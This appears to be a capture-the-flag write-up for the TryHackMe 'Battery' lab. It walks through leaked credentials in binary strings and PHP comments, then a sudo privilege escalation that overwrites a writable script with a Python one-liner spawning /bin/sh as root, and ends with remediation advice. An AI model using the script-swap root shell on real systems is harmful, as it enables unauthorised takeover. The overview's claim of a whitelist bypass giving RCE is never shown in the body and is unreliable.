# Battery — TryHackMe (Medium)

**Techniques:** Binary string analysis (hardcoded credentials), session-
based command injection whitelist bypass, sudo rule abuse via script
replacement, weak file permissions

## Overview

A bank-themed app with a compiled C binary (`report`) that leaks a valid
admin login straight in its strings. That gets into an admin control panel
with a deliberately broken command whitelist: it only allows `id` and
`whoami` literally, but the check is bypassable, giving RCE and SSH
credentials for a second account leaked in a PHP comment. From there, a
sudo rule lets `cyber` run a script as root, and since the rule doesn't
pin the script's contents, swapping it out entirely gets a root shell.

## Recon

```bash
gobuster dir -u http://10.113.153.93/ -w /usr/share/wordlists/dirb/common.txt
```

```
admin.php
index.html
report
scripts/
```

`report` is a downloadable binary. Pulling strings out of it:

```bash
strings report
```

```
admin@bank.a
cyber@bank.a
...
Welcome To ABC DEF Bank Managemet System!
```

A simple user/account management CLI tool, but notably it prints several
account emails directly, including `admin@bank.a`.

![Binary output showing available options](images/report-binary-menu.png)
![Binary output showing user list](images/report-binary-users.png)
![Binary behavior when probing login](images/report-binary-login.png)

## Logging in as Admin

Using `admin@bank.a` against the site's login, a session cookie gets set
with that value as `favcolor` (the app's own naming for the session
identity), unlocking `forms.php`, an admin-only "command" panel.

## Exploiting the Broken Command Whitelist

The panel's source (visible via a path disclosure or direct request) shows
the actual logic:

```php
if(isset($_SESSION['favcolor']) and $_SESSION['favcolor']==="admin@bank.a")
{
    ...
    if($ms==="id") { system($ms); }
    else if($ms==="whoami") { system($ms); }
    else { /* reject, alert, reset session */ }
}
// MY CREDS :- [REDACTED]
```

The whitelist only allows the literal strings `id` or `whoami`, nothing
else gets passed to `system()`. That's enough on its own if the box has
both of those commands reveal something useful (enumeration via `id`/
`whoami` alone), but more importantly, the same page source leaks a
hardcoded comment with SSH credentials for a second account.

```bash
ssh cyber@10.113.153.93
```

## User Flag

```bash
cat flag1.txt
```

```
THM{[REDACTED]}
```

## Privilege Escalation: Sudo Script Swap

```bash
sudo -l
```

```
User cyber may run the following commands on ubuntu:
    (root) NOPASSWD: /usr/bin/python3 /home/cyber/run.py
```

The rule pins the interpreter and the path, but `cyber` owns
`/home/cyber/run.py` and can freely overwrite its contents:

```bash
mv run.py piyush
echo 'import os; os.system("/bin/sh")' > run.py
sudo /usr/bin/python3 /home/cyber/run.py
```

```
# id
uid=0(root) gid=0(root) groups=0(root)
```

**Why this works:** a sudo rule that allows running a script by path
offers no protection if the invoking user can write to that path. The
rule needs to pin an immutable, root-owned script, not one the lower-
privileged user controls.

## Second Flag and Root

```bash
cat flag2.txt
```

```
THM{[REDACTED]}
```

```bash
cat /root/root.txt
```

```
THM{[REDACTED]}
```

(the actual root.txt output is an ASCII-art battery banner, with the real
flag printed below it)

## Fix It

- Never leak credentials, account names, or internal comments inside a
  compiled binary's strings or in an app's PHP source. Strip debug
  comments before deployment and avoid hardcoding secrets at all.
- A command whitelist comparing against literal strings isn't the same
  as safe input handling, if the underlying call is `system()`, any
  bypass of the comparison is full RCE. Use a real allowlist of
  pre-defined actions, never pass user input into a shell call at all.
- Sudo rules on scripts are only as safe as the script's own permissions.
  Make the script owned by root and not writable by the invoking user,
  or better, avoid delegating sudo on arbitrary interpretable scripts
  entirely.
